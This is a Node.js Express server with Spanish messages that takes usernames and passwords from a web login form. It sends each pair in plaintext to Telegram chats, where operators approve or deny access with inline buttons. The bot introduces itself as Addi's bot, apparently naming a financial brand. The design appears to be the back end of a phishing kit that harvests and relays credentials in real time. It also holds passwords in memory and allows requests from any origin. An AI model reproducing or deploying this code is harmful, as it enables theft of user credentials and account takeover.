require('dotenv').config();
const express = require('express');
const path = require('path');
const { v4: uuidv4 } = require('uuid');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
const port = process.env.PORT || 3000;
const botToken = process.env.TELEGRAM_BOT_TOKEN;
const adminChatIds = (process.env.TELEGRAM_ADMIN_CHAT_IDS || process.env.TELEGRAM_ADMIN_CHAT_ID || '')
  .split(',')
  .map(id => id.trim())
  .filter(id => id);

app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*');
  res.header('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Content-Type,Authorization');

  if (req.method === 'OPTIONS') {
    return res.sendStatus(204);
  }

  next();
});

if (!botToken || adminChatIds.length === 0) {
  console.error('ERROR: Define TELEGRAM_BOT_TOKEN y TELEGRAM_ADMIN_CHAT_IDS (o TELEGRAM_ADMIN_CHAT_ID) en las variables de entorno.');
  process.exit(1);
}

const bot = new TelegramBot(botToken, { polling: true });
const loginRequests = new Map();

bot.onText(/\/start/, async msg => {
  const chatId = msg.chat.id;
  await bot.sendMessage(chatId, 'Hola 👋 El bot de Addi ya está listo. Envía una solicitud desde la web para recibir la aprobación en Telegram.');
});

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/login', (req, res) => {
  const { username, password } = req.body;
  if (!username || !password) {
    return res.status(400).json({ error: 'Usuario y clave son obligatorios.' });
  }

  const requestId = uuidv4();
  const request = {
    id: requestId,
    username,
    password,
    status: 'pending',
    createdAt: Date.now(),
  };
  loginRequests.set(requestId, request);

  const messageText = `Solicitud de acceso nueva:\nUsuario: ${username}\nContraseña: ${password}\nId de solicitud: ${requestId}`;

  adminChatIds.forEach(chatId => {
    bot.sendMessage(chatId, messageText, {
      reply_markup: {
        inline_keyboard: [[
          { text: '✅ Yes', callback_data: `approve:${requestId}` },
          { text: '❌ No', callback_data: `deny:${requestId}` }
        ]]
      }
    }).catch(err => {
      console.error(`Error al enviar mensaje al bot de Telegram (chatId: ${chatId}):`, err);
    });
  });

  res.json({ requestId });
});

app.get('/api/status/:id', (req, res) => {
  const request = loginRequests.get(req.params.id);
  if (!request) {
    return res.status(404).json({ error: 'Solicitud no encontrada.' });
  }
  res.json({ status: request.status });
});

bot.on('callback_query', async callbackQuery => {
  const data = callbackQuery.data || '';
  const separatorIndex = data.indexOf(':');
  const action = separatorIndex >= 0 ? data.slice(0, separatorIndex) : data;
  const requestId = separatorIndex >= 0 ? data.slice(separatorIndex + 1) : '';
  const request = loginRequests.get(requestId);

  if (!request) {
    await bot.answerCallbackQuery(callbackQuery.id, { text: 'Solicitud no encontrada.', show_alert: true });
    return;
  }

  if (request.status !== 'pending') {
    await bot.answerCallbackQuery(callbackQuery.id, { text: `Solicitud ya procesada: ${request.status}.`, show_alert: true });
    return;
  }

  if (action === 'approve') {
    request.status = 'approved';
    await bot.answerCallbackQuery(callbackQuery.id, { text: 'Acceso aprobado.', show_alert: false });
    await Promise.all(adminChatIds.map(chatId =>
      bot.sendMessage(chatId, `Acceso aprobado para ${request.username}.`).catch(err => {
        console.error(`Error al enviar mensaje al bot de Telegram (chatId: ${chatId}):`, err);
      })
    ));
  } else if (action === 'deny') {
    request.status = 'denied';
    await bot.answerCallbackQuery(callbackQuery.id, { text: 'Acceso denegado.', show_alert: false });
    await Promise.all(adminChatIds.map(chatId =>
      bot.sendMessage(chatId, `Acceso denegado para ${request.username}.`).catch(err => {
        console.error(`Error al enviar mensaje al bot de Telegram (chatId: ${chatId}):`, err);
      })
    ));
  } else {
    await bot.answerCallbackQuery(callbackQuery.id, { text: 'Acción inválida.', show_alert: true });
  }
});

app.listen(port, () => {
  console.log(`Servidor iniciado en http://localhost:${port}`);
});
